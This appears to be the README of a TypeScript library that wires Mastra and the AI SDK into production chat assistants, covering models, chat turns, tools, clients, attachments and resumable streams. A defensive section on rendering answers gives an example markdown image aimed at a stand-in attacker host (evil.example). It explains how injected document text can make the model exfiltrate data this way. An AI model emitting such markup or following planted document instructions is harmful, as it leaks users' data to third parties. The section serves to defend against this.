# better-mastra

A small layer on [Mastra](https://mastra.ai) and the [AI SDK](https://ai-sdk.dev) for production chat assistants: one model registry across providers, a chat turn with auth, locks, limits and approvals, streams that survive a dropped connection, and chat clients for React, React Native and Vue.

It stays thin. Mastra runs the agent and keeps the memory, the AI SDK owns the messages and the stream; this package wires them together the way a production app needs and leaves both reachable.

## Install

```sh
bun add better-mastra @mastra/core @mastra/memory @mastra/ai-sdk ai zod
```

ESM only, Node 20+ or Bun. Every peer is optional and loaded only by the subpath that needs it (the table below says which), so a client-only app or one that uses only the MCP relay installs no Mastra. The line above is what a server with a chat needs; add `@mastra/pg` and `pg` for `better-mastra/pg`, `hono` for `better-mastra/hono`, `react` or `vue` for the bindings, and a provider SDK (`@openrouter/ai-sdk-provider`, `@ai-sdk/anthropic`, …) for each model route you give a key.

## What's in it

| Import | What it gives you | Needs |
| --- | --- | --- |
| `better-mastra` | Memory preset, health check, ordered shutdown | `@mastra/core`, `@mastra/memory` |
| `better-mastra/pg`, `better-mastra/libsql` | Mastra storage on Postgres or libSQL that survives dropped connections | `@mastra/pg` + `pg`, or `@mastra/libsql` |
| `better-mastra/models` | Model registry (`route/model@effort` ids), prompt caching, OpenRouter batching, pricing | `ai`, `@ai-sdk/provider`, a provider SDK per route |
| `better-mastra/openrouter` | One OpenRouter route, synchronous, for building models at import time | `@openrouter/ai-sdk-provider` |
| `better-mastra/turn` | `runChatTurn`, the chat agent, request context, reply suggestions, thread handlers | `@mastra/core`, `@mastra/memory`, `@mastra/ai-sdk`, `ai`, `zod` |
| `better-mastra/protocol` | The wire contract: part names, refusal codes, outcomes, `chatTurnBodySchema`, the thread schemas, attachment urls | `zod` (`ai` types only); safe in a browser |
| `better-mastra/attachments` | Files on chat messages: the part a thread stores, the readers that turn it back, the processor that shows images | `@mastra/core` and `ai` types only |
| `better-mastra/hono` | The chat route (`POST`, stream, stop) and a local Mastra Studio mount | `hono` (Studio: `@mastra/hono`) |
| `better-mastra/resumable` | Turns that keep running past a disconnect, reconnectable across replicas; a thread lock | a Redis client, or none |
| `better-mastra/tools` | `defineTool`: a tool plus its tier, card and hidden inputs; deferred tools; dry runs | `@mastra/core`, `zod` |
| `better-mastra/client` | Framework-free chat session: turns, approvals, client actions, resume, tool cards, attachment drafts | `ai`, `zod` |
| `better-mastra/react`, `better-mastra/vue` | Hooks/composables and `ToolParts` over a chat session | `ai`, `zod`, `react` or `vue` |
| `better-mastra/react/markdown` | Streaming markdown for React Native, word by word with fade-in | `react-native`, `react-native-markdown-display` |
| `better-mastra/dictation` (`/react`, `/vue`, `/server`) | Live speech to text with Soniox | `react` or `vue` for the bindings |
| `better-mastra/embeddings` | Cached query embeddings and batched document embeddings | `ai` |
| `better-mastra/usage` | Metered `generateText`/`generateObject`, model budgets, per-user rate limits | `ai`, `@ai-sdk/provider` |
| `better-mastra/analytics` | A span processor that strips conversation text, a turn's model calls, PostHog LLM analytics | `@mastra/core` types, `zod` |
| `better-mastra/evals` | Eval cases, checks and an LLM judge, run through your production turn | `@mastra/core`, `ai`, `zod` |
| `better-mastra/mcp-relay` | Another MCP server's tools offered on your own MCP server, called as the current user | `@modelcontextprotocol/client` (+ `/server` for `withRelayedTools`) |
| `better-mastra/mcp-relay/mastra` | A relay's tools as `defineTool` agent tools, called as the run's caller | `@modelcontextprotocol/client`, `@mastra/core` |

Two CLIs ship with it: `better-mastra-evals` and `better-mastra-tool-manifest`.

Upgrading: [UPGRADING.md](./UPGRADING.md) lists, per release, the removed exports with their replacements, the wiring as code and a check for duplicate peers. It ships in the package beside `CHANGELOG.md`.

## Quick start

### Server

```ts
import { Mastra } from '@mastra/core'
import { Hono } from 'hono'
import { createMemory } from 'better-mastra'
import { createChatRoute } from 'better-mastra/hono'
import { createLlmRegistry } from 'better-mastra/models'
import { pgStorage } from 'better-mastra/pg'
import { chatTurnBodySchema, createChatAgent, runChatTurn } from 'better-mastra/turn'
import { RequestContext } from '@mastra/core/request-context'

const llms = await createLlmRegistry({ keys: { openrouter: process.env.OPENROUTER_API_KEY } })
const storage = pgStorage({ connectionString: process.env.DATABASE_URL })
const memory = createMemory({ storage: storage.store })
const agent = createChatAgent({ id: 'chat', memory })
// Your own logger, or false: Mastra's default console logger can write a run's inputs and tool results.
const mastra = new Mastra({ agents: { chat: agent }, storage: storage.store, logger: false })

await storage.init() // once, in the process that migrates

const app = new Hono()

app.route('/', createChatRoute({
	path: '/chat',
	auth: (c) => getUser(c), // null answers 401
	parseBody: (json) => chatTurnBodySchema.safeParse(json).data, // undefined answers 400
	runTurn: (request) =>
		runChatTurn(request, {
			mastra,
			agentId: 'chat',
			memory,
			resolveScope: async ({ auth }) => ({ userId: auth.id }),
			deriveThreadKey: (scope, body) => ({ threadId: body.threadId, resourceId: `user:${scope.userId}` }),
			prepare: async () => {
				const { model, providerOptions } = llms.resolveLlm('google/gemini-3.5-flash@low')
				return {
					requestContext: new RequestContext(),
					plan: { instructions: 'You are a helpful assistant.', model, providerOptions, maxSteps: 8 }
				}
			}
		})
}))
```

`chatTurnBodySchema` (also in the browser-safe `better-mastra/protocol`) parses the body the chat session sends. It is a plain zod object, so zod's own `omit` and `extend` make it yours, and `parseChatTurnBody(schema, json)` parses with it and then checks every message part with the AI SDK:

```ts
const bodySchema = chatTurnBodySchema
	.omit({ threadId: true }) // the server derives the thread
	.extend({
		messages: chatTurnBodySchema.shape.messages.min(1).max(50),
		resume: chatResumeSchema.extend({ data: myResumeData }).optional(),
		locale: z.enum(['da', 'en'])
	})

parseBody: (json) => parseChatTurnBody(bodySchema, json) // undefined answers 400
```

`createChatRoute({ bodySchema })` is the same as that `parseBody`. Put the app's own checks on the schema with zod's `refine`, async ones too. A body that fails one answers 400:

```ts
const bodySchema = chatTurnBodySchema.refine((body) =>
	body.messages.every((message) =>
		message.parts.every((part) => part.type !== 'file' || part.mediaType === 'image/png')
	)
) // only PNG screenshots may be attached
```

The check runs before the AI SDK checks the parts, so read a part's fields as untrusted. A check that needs the caller belongs in `parseBody`.

`defineChatErrors` gives an app its own refusal codes beside the built-in ones:

```ts
export const chatErrors = defineChatErrors({
	codes: { workspace_forbidden: 403, chat_model_forbidden: 403 },
	rename: { forbidden: 'workspace_forbidden', not_found: 'workspace_forbidden' }
})

chatErrors.codes // every code a client can get, typed: the built-in ones kept, then your own
chatErrors.refusal('chat_model_forbidden') // for gate and admit
chatErrors.bodySchema // the { error } body, for the client
runChatTurn(request, { refusals: chatErrors.refusals /* … */ }) // also on createChatRoute
```

`runChatTurn` takes the rest as optional ports: `gate` (access and consent), `lock` (one turn per thread; `createThreadLock` in `better-mastra/resumable` is one), `admit` (usage limits), `sinks` (tool, usage and finished-turn events), `replySuggestions`, `deriveTitle`. Every refusal reaches the client as a fixed error code, never a raw error, and every failure is logged with the stage it happened in. A user message over `maxMessageLength` (32,000 characters) is refused as `message_too_long` (413), so the client can say why.

A model call that ends on its output-token limit (`plan.maxOutputTokens`, or the model's own) is not an answer: the text stops mid-sentence, and a tool call the model was still writing never runs. Mastra's `finish` chunk says so (`finishReason: 'length'`), and the turn reads it from there: the outcome is `truncated`, no replies follow, `sinks.scoreTurn` is not called, and the chat session ends the user turn as failed with `{ kind: 'truncated' }`. Reasoning tokens count toward the limit, so size it for the longest tool input plus the reasoning before it.

`sinks.turnFinished` gets the outcome (`turnOutcomes`: `answered`, `truncated` when the model reached its output-token limit, `stopped`, `interrupted` when a newer turn or a shutdown ended it, `budget_stop`, `timeout`, `error`) and the run's `usage`, typed for `readStreamTextUsage`, `llms.cost` and `withUsage().meterStream(event.usage, …)`. It also carries `stageMs` (how long `scope`, `gate`, `thread`, `thread_lock`, `usage_limit`, `preparation` and `model` each took before the stream started) and `streamStartedMs`, so the wait before the first token can be split into your ports, Mastra's start and the model: `timeToFirstTextMs - streamStartedMs` is the model's share. A sink or callback that throws, or returns a promise that rejects, is logged as `a turn port failed` and the turn goes on: reporting never cuts an answer or keeps the thread lock.

### Client

```tsx
import { createChatFetch, createChatSession } from 'better-mastra/client'
import { useChatSession } from 'better-mastra/react' // or 'better-mastra/vue'

const session = createChatSession({
	threadId,
	transport: { api: '/chat', fetch: createChatFetch({ onUnauthorized: signOut }) }
})

function Chat() {
	const { messages, status, send, stop } = useChatSession(session, { throttleMs: 50 })
	// …
}
```

The session lives outside the framework, so every screen showing the thread shows the same running answer. `createChatSessions` keeps one per thread and stops the ones off screen.

## Models (`better-mastra/models`)

Every model sits behind one id: `route/model@effort`. The route picks the provider, the effort sets reasoning:

```ts
const llms = await createLlmRegistry({
	keys: {
		openrouter: process.env.OPENROUTER_API_KEY,
		anthropic: process.env.ANTHROPIC_API_KEY
	}
})

llms.resolveLlm('anthropic-direct/claude-sonnet-5-5@medium') // { model, providerOptions, route, modelId }
llms.resolveLlm('google/gemini-3.5-flash') // no known prefix: OpenRouter
llms.resolveMastraLlm('google/gemini-3.5-flash') // typed for a Mastra agent
await llms.cost({ modelId, steps, usage }) // reported by the route, or estimated from pricing
```

`usage` takes a turn's `readStreamTextUsage(event.totalUsage)` as it is, cache reads (`cacheReadTokens`) and writes included, so `llms.cost({ modelId, steps: event.steps, usage: readStreamTextUsage(event.totalUsage) })` needs no remapping.

A route without a key is not loaded, nor is its SDK, so missing optional peers never break startup. Built-in routes: `openrouter`, `anthropic-direct`, `openai-direct`, `requesty`, `inception`, `vertex-eu`; add or replace routes with `routes`. Keep the full id in config and metrics; only the SDK sees the provider's id. `parseModelId(id, { routes })` reads an id the same way without loading the registry or its keys.

A model missing from the pricing table costs `null` on a route that does not report its own spend (Vertex, Inception, the direct APIs); pass `pricing` for the models you use.

Also here: `withLlmMode('batch')` to send background work through OpenRouter's Batch API, `anthropicSafeZodSchema`, `estimateModelCostUsd`, and `AiBillingError` for 402s.

## Chat turn (`better-mastra/turn`)

- **`createChatAgent`**: a Mastra agent whose instructions, model, tools and options come from the turn plan `prepare` returns, so "what does the model get" has one answer. Turn and first-chunk timeouts, a tool-call budget, retries on provider failure, and `stopAfterTools` to end a run after a question card or a handoff.
- **`runChatTurn`**: one chat request after authentication (see the quick start).
- **`defineRequestContext(schema)`**: typed request context values; `defineRequestContextHolder` for values that must never be serialized into a snapshot or span.
- **`createThreadHandlers`**: list, read and delete the caller's threads, and rate answers. Its `ownsThread(scope, threadId)` is the check `createChatRoute` needs with `resumable`, from the `resourceId(scope)` it already has; pass the handlers `resumable` so a first turn still running counts too. With `belongsTo`, that running first turn answers `undefined` until its thread is stored, since the stream knows only the resource and not which member started it. Without the handlers, `ownsThread({ memory, threadId, resourceId, resumable })` answers the same. Their inputs and outputs on the wire are zod schemas in `better-mastra/protocol`: `listThreadsInputSchema`, `getThreadInputSchema`, `deleteThreadInputSchema`, `threadSummarySchema` (ISO dates, no title as null) and `pendingChangeSchema`. Narrow the thread id to yours with `.extend({ threadId: z.uuid() })`.
- **`sweepOldThreads`** and **`sweepAbandonedRuns`**: nothing runs them for you. Without a scheduled job of yours, old threads (with the customer text they quote) and suspended approvals stay in the `mastra` schema for good. `sweepAbandonedRuns` takes the `workflows` store or the `memory` it is read from, and `lock: threadLock` to leave a run a turn is resuming.
- **`deleteResourceThreads({ memory, resourceId, agent })`**: deletes all of a user's threads when the account goes, each with `deleteThreadEverywhere`. A plain `memory.deleteThread` leaves the suspended runs behind, and they quote the conversation. Returns how many it deleted; with `onError` one failing thread does not stop the rest. The thread row goes last, so a thread whose delete failed partway is still listed, and running it again finishes it.
- **`createReplySuggestionsAgent`**: short replies offered after an answer. They stream after the answer's `finish`, so the answer never waits for them: the chat session ends its turn when the answer is complete and takes the replies as they arrive. `replySuggestions: { holdFinish: true }` keeps the `finish` until they are in, for a client that stops reading there. Pass `providerOptions` (as `resolveLlm()` returns them) to set the reasoning effort: a model left at its provider's default can think for longer than the replies are worth.
- **`defineModelArms`**: model experiments by thread: a thread keeps its arm for life.

The plan splits instructions three ways so the provider's cache keeps hitting: `instructions` (stable, cached), `perRequestInstructions` (per thread), and `signal` (per request, sent after the user's message and never stored).

`instructions` is a string, or a list of stable blocks that each become a system message ending in a cache breakpoint. Put what every user shares first and what one workspace shares after it, and the first block and the tools are read from the provider's cache across users:

```ts
plan: {
	instructions: [rulesAndCatalogue, workspaceFacts], // shared by everyone, then per workspace
	perRequestInstructions: threadFacts, // no marker
	signal: `Now on ${page}.`
}
```

Anthropic takes four breakpoints per request and the conversation uses two, so at most two blocks are marked: of more, only the last two are, and the earlier ones still sit in the cached prefix. Join blocks yourself to choose where the two breakpoints go. On `anthropic-direct` the route's automatic breakpoint would be a fifth, so the route leaves it out for a prompt that arrives with markers of its own, as every chat turn does.

The plan also takes `outputProcessors`, for what code can fix in the answer without a rule in the prompt. A `processOutputStream` that rewrites a `text-delta` changes the text the client streams, a reconnect replays, the thread stores and `sinks.turnFinished` reports alike:

```ts
plan: {
	// …
	outputProcessors: [{
		id: 'plain-dashes',
		processOutputStream: async ({ part }) =>
			part.type === 'text-delta'
				? { ...part, payload: { ...part.payload, text: part.payload.text.replace(/[–—]/g, '-') } }
				: part
	}]
}
```

It sees one delta at a time, so a rewrite of something longer than a character (an id to strip) must keep the unfinished end of a delta back in `state` until the next one arrives.

`prepare` gets the stored `thread` the turn already read for its ownership check, so it need not read it again. After the answer the turn reads the thread once more only when it has a title or a `threadMetadata` value the thread does not hold yet. `asStepModel(model)` types a model for a processor that swaps the step's model (`processInputStep` returning `{ model }`).

## Tools (`better-mastra/tools`)

One definition per tool: the Mastra tool and what the chat knows about it.

```ts
import { defineTool, toToolSet } from 'better-mastra/tools'

export const tools = [
	defineTool({
		tool: { id: 'tasks.create', description: 'Create a task', inputSchema, execute },
		tier: 'approval', // waits for the user's approval; 'read' runs at once
		card: 'task',
		invalidates: ['tasks'],
		hiddenInputs: { workspaceId: (ctx) => context.read(ctx).workspaceId } // never seen by the model
	})
]

const { tools: toolset, toolTiers } = toToolSet(tools) // for the turn plan
```

Tiers are `read` (runs at once, in an eval too), `write` (runs at once, dry in an eval) and `approval` (waits for the user), or your own; every tier but `read` runs dry in an eval. `toToolName('tasks.create')` gives `tasks_create`, typed as that literal, for an id from a dotted procedure name.

The page actions the client sends join the same plan through `clientActionToolSet`. It gives each one a tier, `approval` when it asks the user to confirm and `page` otherwise, and leaves out an action named like a server tool, so the page never decides what a server tool does:

```ts
const page = clientActionToolSet(body.clientTools ?? [], { serverTools: toolset })

plan: { tools: toolset, clientTools: page.clientTools, toolTiers: { ...toolTiers, ...page.toolTiers } }
page.approvalTools // the actions the panel asks to confirm; page.names lists them all
```

`better-mastra-tool-manifest src/tools.ts src/generated/tool-manifest.ts` writes the client's manifest from the same definitions; `--name` names the export, `--type Manifest:./types` annotates it with your type, and `--check` (for CI) fails when the file is out of date. On the client, `createToolRefresh(toolManifest, { tasks: refetchTasks })` is an `onToolResult` that refetches what each tool `invalidates`, typed so a namespace without a refetch fails the typecheck.

`toolInputSchema(zodSchema)` describes a zod input for the model: dates as ISO strings, and without the regular expression zod writes for every string format (190 characters for a UUID, 330 for a datetime, on every request). A standard format loses its `pattern` and its `format`, except a date or time format, which is how the model knows what to write; a pattern you wrote with `.regex()` stays. The server validates with the zod schema either way. `{ stringChecks: 'full' }` sends zod's JSON Schema as it is.

A tool without `execute` is a client tool. `meta` keeps your server's own data on a definition (a gate, a permission) without it reaching the manifest. `deferredTool` and `deferredToolSearch` keep a large tool catalog out of the prompt without breaking Anthropic's prompt cache; `markDryRun` turns every write into a marker for evals. `jsonSchemaInput(schema)` takes a JSON Schema, such as an MCP tool's, as a tool input.

A write tool can carry its `change`: the confirm card's fields (they reach the manifest), a `guard` whose sentence the model reads when the change must not run, the read before the write, and the result with its undo record, which is what the tool returns. Once the write has happened, a failure reaches the model as "could not be read back", never as "nothing changed":

```ts
defineTool({
	tool: { id: 'budget_set', description, inputSchema, execute: ({ budgetId, amount }) => budgets.set(budgetId, amount) },
	tier: 'approval',
	change: {
		confirmFields: [{ path: 'amount', format: { kind: 'amount' } }],
		guard: async ({ input }) => ((await budgets.isClosed(input.budgetId)) ? 'That month is closed.' : undefined),
		readBefore: ({ input }) => budgets.get(input.budgetId),
		toResult: ({ input, before }) => ({
			budgetId: input.budgetId,
			undo: { kind: 'budgetAmount', budgetId: input.budgetId, previous: before.amount, next: input.amount }
		})
	}
})
```

Undo then writes the previous value back only while the target still holds the value the change wrote, so a later edit by the user is never overwritten. `undoTarget` is that rule for one target and `tallyUndo` counts the outcomes:

```ts
const outcome = await undoTarget({
	read: async () => (await budgets.get(record.budgetId))?.amount,
	previous: record.previous,
	next: record.next,
	write: (amount) => budgets.set(record.budgetId, amount)
}) // 'undone' | 'alreadyUndone' | 'changedSince' | 'failed'
```

Whatever `execute` throws is what the model, the stored thread and the client read. With `maskErrors: true` (or `{ sentence, onError }`), only a `ToolRefusal`'s message and an abort get through; any other error goes to `onError` and the model reads one fixed sentence:

```ts
defineTool({
	tool: { id: 'tasks.rename', description, inputSchema, execute: async ({ taskId }) => {
		const task = await tasks.find(taskId)
		if (!task) throw new ToolRefusal('No task has that id.') // the model reads this and can try again
		return tasks.rename(task) // a database error here reaches only your log
	} },
	tier: 'approval',
	maskErrors: { onError: (error, { tool }) => logger.error('tool failed', { tool, error }) }
})
```

## Chat client (`better-mastra/client`, `/react`, `/vue`)

`createChatSession` owns one conversation: the AI SDK `Chat`, a turn reducer around it, approvals, suspended runs, and client actions.

- **Client actions**: `defineClientAction({ name, description, inputSchema, handler })` gives the model a tool that runs on the device (navigate, open a sheet). Pass them as `clientActions`, read per request, so the screen on top decides.
- **Screen context**: `createScreenContextStack` plus `useScreenContext(stack, { read, actions })` tells the chat what the user is looking at.
- **Tool cards**: `createCardRegistry({ schemas, toolCard })` resolves tool parts to typed cards; `<ToolParts parts registry cards Steps />` draws them, folding runs of steps into an activity list.
- **Streaming text**: `useWordReveal(text, streaming)` reveals whole words every 40 ms. In React Native, `<StreamingMarkdown text streaming />` from `better-mastra/react/markdown` renders it, re-parsing only the last paragraph. It takes your own `rules` (a code block, a table) and `markdownit` parser, so one component draws the streaming and the finished answer; keep both objects' identity stable.
- **Resume**: with `resume: true` and `resumeOn: [resumeOnVisible, resumeOnOnline]` (or `resumeOnAppActive(AppState)` and `resumeOnNetworkRegain(NetInfo)` in React Native) the session reattaches to a running answer.

- **Events**: `onToolResult` per tool result, `onSaved` when a request ended with its answer stored (never for a stop, a failure or a reattach that found nothing), `onFailure` for analytics. A turn that ends `failed` says why in `failure.kind`: `refused`, `server-error`, `connection-lost`, `follow-up-budget-exhausted`, or `truncated` when the model reached its output-token limit, where Try again writes the answer again. `pendingApproval(turn)` is the approval a waiting turn waits for. `prepareBody(request, body)` gets the default body to add your fields to. A refusal carries `retryAfterSeconds` when the server sent one.

### What a chat panel draws

The session's state is low-level; the helpers below read it the way a chat panel draws it, so the app keeps only its own sentences and markup.

- **Turn view**: `readTurnView(session.getSnapshot(), session.chat.getSnapshot(), { reasoningVisible, showsProgress, loading })` gives `busy`, `waiting`, `queued` (the message held while the turn runs), `problem`, `listStatus` (`ready`, `submitted` while loading or thinking, `streaming`), `thinking` (busy with nothing on screen showing the work), `pendingApproval` with the `input` its tool would run with, `latestAssistantId` (the answer that stays open while `busy`) and the session's `changeMarks`. The bindings return it as `view`, with `respondToApproval(approvalId, approved, reason?)` for that approval: it answers only while the view still shows that id, and returns false otherwise, so a dialog left open across a thread switch never answers the next thread's approval. Both are on Vue's `useChatSession` and `useChatThread` (which passes its own `loading`), React's `useChatSession`. Pass the options as `turnView` (a getter in Vue). `showsProgress(message)` counts progress the app draws itself, such as an activity list with a "Working on it" header.
- **Problems**: `problem` is a `TurnProblem`: a failed turn's `connection-lost`, `follow-up-budget-exhausted`, `truncated`, `server-error` (with `message`, the sentence the server's stream ended with, to show as it is, and `error`, the raw error for logs: a failed response's or the network's text never reaches `message`) or `refused` (with its `code` and `retryAfterSeconds`), or `stopped` with the `reason` the server stopped the answer early for, such as `TOOL_CALL_BUDGET_STOP_REASON`. `canRetry` says whether Try again helps. The app maps it to copy:

  ```ts
  import { TOOL_CALL_BUDGET_STOP_REASON, type TurnProblem } from 'better-mastra/client'
  import { typedSwitch } from 'hanzio'

  const sentence = (problem: TurnProblem) =>
  	typedSwitch(problem, 'kind', {
  		'connection-lost': () => t('chat.networkError'),
  		'follow-up-budget-exhausted': () => t('chat.stopped'),
  		truncated: () => t('chat.cutOff'),
  		'server-error': ({ message }) => message ?? t('chat.somethingWentWrong'),
  		refused: ({ code }) => refusalSentence(code), // usage_limited, message_too_long, turn_in_progress, …
  		stopped: ({ reason }) => (reason === TOOL_CALL_BUDGET_STOP_REASON ? t('chat.stopped') : t('chat.somethingWentWrong'))
  	})
  ```
- **Composer**: `useChatComposer(thread, { files, uploading, queue })` (Vue and React) returns `text` (with `setText` in React), `canSend` and `submit()`. A message the turn hands back (`restoredDraft`) returns to the field once, and only into an empty one. Text queues while the turn runs; a message with files never does, and nothing goes out while `uploading()` is true. With `queue: false`, no text queues either: `canSend` is false and `submit()` returns false until the turn ends, and the text stays in the field. `submit()` clears the text when the message went out; reset the attachments when it returns true. The composer hands the text over as typed, and the turn trims it before it sends or queues it, so leading and trailing whitespace never reach the server.
- **Tool status**: `toolPartStatus(part, { ...view, messageId: message.id })` reads a tool part as `running`, `waiting`, `done`, `failed` or `declined`. A call still without a result once the turn is no longer busy never ran, so it is `failed` instead of a spinner that turns for ever; while the turn `waiting`s for the user it is `waiting`. `busy` and `waiting` are about the newest answer (`latestAssistantId`), not the whole thread. With `messageId`, a call cut off in an older answer is `failed` while a new answer streams; without it, that call reads `running`. A change the session marked (`changeMarks`, on the view) reads `failed` once the server no longer has it, and `declined` when the user moved on, instead of `waiting` for ever. `registry.fold(parts, { ...view, messageId: message.id, last })` gives each `steps` group `working` (a step runs, or the group ends the message while busy) and a `failed` count, read the way `toolPartStatus` reads each step. Without a card registry, `foldToolParts(parts, { isStep, ...view, messageId: message.id, last })` folds the parts themselves by your own `isStep(part)`, with the same keys, `working` and `failed`; leave out the parts that draw nothing first. `<ToolParts busy waiting changeMarks messageId latestAssistantId last>` passes the same options to `fold` and its `working` and `failed` to `Steps`, so its count matches each card's `toolPartStatus`.
- **Labels**: `describeToolInput(input, { limit: 6, maxLength: 80, omit: [] })` gives one `{ key, value }` line per field with a value, for an approval prompt. `limit: Infinity` gives a line for every field, and `maxLength: Infinity` never clips a value. `humanizeToolName(name)` reads `navigateToPage` as "Navigate to page"; with `{ namespaceSeparator: '_', withoutNamespace }` it reads `deal_getKanbanStats` as "Get kanban stats".

Nothing in `/client` or `/react` touches the DOM, so both run in React Native.

### Rendering an answer on the web

The answer is untrusted text: the model writes it from whatever its tools read, and a document can tell it what to write. A markdown renderer built for your own content will happily load `![](https://evil.example/?d=…)` as the answer streams, sending what the model read to another host with no click. Render answers with raw HTML off, no images or other remote loads, and links limited to `isSafeUrl` from `better-mastra/client` (the React Native `StreamingMarkdown` already does this). With markdown-it:

```ts
import MarkdownIt from 'markdown-it'
import { isSafeUrl } from 'better-mastra/client'

const answerMarkdown = new MarkdownIt({ html: false, linkify: true })
answerMarkdown.disable(['image'])
answerMarkdown.validateLink = (url) => isSafeUrl(url)
// Open links in a new tab without the opener.
answerMarkdown.renderer.rules.link_open = (tokens, i, options, _env, self) => {
	tokens[i]?.attrSet('target', '_blank')
	tokens[i]?.attrSet('rel', 'noopener noreferrer nofollow')
	return self.renderToken(tokens, i, options)
}

const html = answerMarkdown.render(text)
```

## Attachments (`better-mastra/attachments`)

A file uploads first, through your own route; the message then carries an AI SDK file part whose url is `<scheme>:<id>`, which nothing can fetch. Before Mastra stores the message, `resolveMessages` turns each such part into a text part that names the file and, for a document, carries its text fenced as untrusted, with the attachment under `providerMetadata.<namespace>.attachment`. The stored thread holds no bytes and no URL that expires. `processor` puts the image after its line for each model call only, and `toFileParts` gives `getThread` the file part back.

Storage stays yours: `load` gets each requested id with the filename its part gave and answers the caller's own attachments (and marks them sent), `loadImages` reads the images as bytes or an `https:` URL the provider fetches. Metadata under the namespace that a client sent is dropped from every part first, so a forged part cannot point at someone else's file.

```ts
import { attachmentRefs } from 'better-mastra/protocol' // also in better-mastra/client
import { defineChatAttachments } from 'better-mastra/attachments'

export const attachmentUrls = attachmentRefs({ scheme: 'attachment:', isId: isUuid })

export const chatAttachments = defineChatAttachments<{ userId: string; threadId: string }>({
	refs: attachmentUrls,
	namespace: 'myapp',
	// Claims an unsent upload for this thread in one statement, then answers what the thread holds.
	load: (requested, { userId, threadId }) => db.ownAttachments(requested, userId, threadId), // [{ id, mediaType, kind, text, truncated }]
	loadImages: async (ids, { requestContext, signal }) => {
		// The caller's, sent in the thread this run is on (`MASTRA_THREAD_ID_KEY`).
		const rows = await db.ownImages(ids, userOf(requestContext), threadOf(requestContext))
		return new Map(rows.map((row) => [row.id, readObject(row.key, { signal })])) // a promise per image
	},
	onImageError: 'fail' // or 'skip': the line goes alone and `logger.warn` says why
})

createChatAgent({ id: 'chat', memory, processors: [chatAttachments.processor] })

runChatTurn(request, {
	prepare: async ({ scope, messages, threadKey }) => ({
		requestContext: chatContext.create({ userId: scope.userId }, threadKey),
		plan: planFor(scope),
		messages: await chatAttachments.resolveMessages(messages, { userId: scope.userId, threadId: threadKey.threadId })
	})
})

// getThread
messages: page.messages.map(chatAttachments.toFileParts)
```

At most 20 ids resolve per request (`maxPerRequest`), and each attachment's content goes into a prompt once: a later part with the same id reads as a reference to the one above (`document.repeated`), and the image is not sent again. Each image is read once per request and reused by every model call of it; `imageTimeoutMs` (20 s) bounds the read even when `loadImages` ignores its signal. The name and id are quoted on one line and both fence markers are escaped, so neither a filename nor a document can write outside its fence. `describe` changes the text the model reads; `describeAttachment(attachment, document, { idLabel, truncatedNote })` is the default, for wrapping. `legacy` reads metadata your app stored before it adopted this.

On the client, `createAttachmentDraft` (with `useAttachmentDraft` in `/react` and `/vue`) holds the files on the next message: each uploads when it is added, `parts()` are the finished ones and `uploading()` holds Send. The hooks cancel the uploads still running when the component unmounts or the scope ends, without an `onError`. The checks, the upload and every sentence stay yours:

```ts
const draft = useAttachmentDraft<File>({
	maxCount: 5,
	refuse: ({ name, size, mediaType }) => (isAllowed(mediaType, size) ? null : t('attachments.refused', { name })),
	upload: async (file, { name, mediaType }, signal) =>
		attachmentUrls.part({ id: await uploadAttachment(file, name, mediaType, signal), name, mediaType }),
	onError: (message) => toast(message),
	tooMany: (count) => t('attachments.tooMany', { count }),
	uploadFailed: (name) => t('attachments.uploadFailed', { name })
})

if (!draft.uploading() && session.send(text, { files: draft.parts() })) draft.reset()
```

`mediaTypeOf(file, extra?)` is the type a browser left empty, read from the extension.

## Runtime presets

Storage and memory presets are synchronous; pools connect on their first query, so a process can build its Mastra at import time:

```ts
import { Mastra } from '@mastra/core'
import { createMemory, shutdown } from 'better-mastra' // presets come from the package root
import { openRouterRoute } from 'better-mastra/openrouter'
import { pgStorage } from 'better-mastra/pg' // or libsqlStorage from 'better-mastra/libsql'

const storage = pgStorage({ connectionString: process.env.DATABASE_URL })
const models = openRouterRoute({ apiKey: process.env.OPENROUTER_API_KEY })
const memory = createMemory({ storage: storage.store, observer: models.model('google/gemini-3.5-flash') })
export const mastra = new Mastra({ storage: storage.store })

await storage.init() // once, in the process that migrates

// on SIGTERM: memory work settles, Mastra drains, then storage closes
await shutdown({ mastra, memory, storage })
```

`pgStorage` keeps Mastra in its own schema (`mastra`, plus `mastra_observability`), turns keep-alive on and logs a severed idle connection instead of crashing. `storage.postgres` is the same store typed as `@mastra/pg`'s `PostgresStoreVNext` (`PostgresStore` with `observabilitySchema: false`), for code that names that type. `createMemory` keeps message history in thread scope; pass `observer` to turn on observational memory. `observationMessageTokens` (15,000) is when observations replace raw messages, and `reflectionObservationTokens` (Mastra's 40,000) is when the Reflector condenses the observations: lower it to keep a long-running thread's prompt small. `checkHealth({ checks })` pings stores and checks provider keys without spending tokens.

`pgStorage` and `libsqlStorage` from the package root are the same presets loaded on call (they return promises); they stay for compatibility.

## Resumable streams (`better-mastra/resumable`)

Opt-in. A dropped connection no longer aborts the turn: the client reconnects with AI SDK `reconnectToStream` (`useChat({ resume: true })`) and gets a full replay of the current assistant message plus the live tail (`resumeStreamIsReplay: true`, the `DefaultChatTransport` default).

With the chat route, pass the registry and an ownership check; the route then adds `GET {path}/:threadId/stream` and `POST {path}/:threadId/stop`, which the chat client in `better-mastra/client` already calls:

```ts
import { RedisClient } from 'bun'
import { createChatRoute } from 'better-mastra/hono'
import { bunRedis, createResumableStreams } from 'better-mastra/resumable'

// A command client with command timeouts cannot duplicate itself: pass `connect` for the blocking connections.
const resumable = createResumableStreams({
	redis: bunRedis(commands, { connect: () => new RedisClient(process.env.REDIS_URL) })
})

app.route('/', createChatRoute({
	path: '/chat', auth, bodySchema, runTurn, resumable,
	ownsThread: (threadId, auth) => threads.ownsThread(scopeOf(auth), threadId) // createThreadHandlers({ resumable, … })
}))

// shutdown: new turns get 503 { status: 'draining' }, which the client retries; active ones get drainTimeoutMs (90 s)
await resumable.close()
```

`close()` waits up to `drainTimeoutMs` (90 s, past the agent's 80 s turn timeout) for running turns, then aborts the rest; keep your platform's shutdown grace longer than that. A turn the registry aborts carries the reason (`stop`, `superseded`, `shutdown`) on its signal, and only `stop` counts as the user stopping.

Leave `redis` out for one process (local development, a single instance): turns are then resumable and stoppable on that process only.

Without the route, wire it yourself:

```ts
// POST /chat/:threadId — do not tie the run to request.signal
const abort = new AbortController()
const stream = await resumable.start({ threadKey: threadId, stream: uiMessageStream, abort })

// GET /chat/:threadId/stream
const resumed = await resumable.reconnect(threadId, request.signal)
if (!resumed) return new Response(null, { status: 204 })

// POST /chat/:threadId/stop — works from any replica
await resumable.stop(threadId)
```

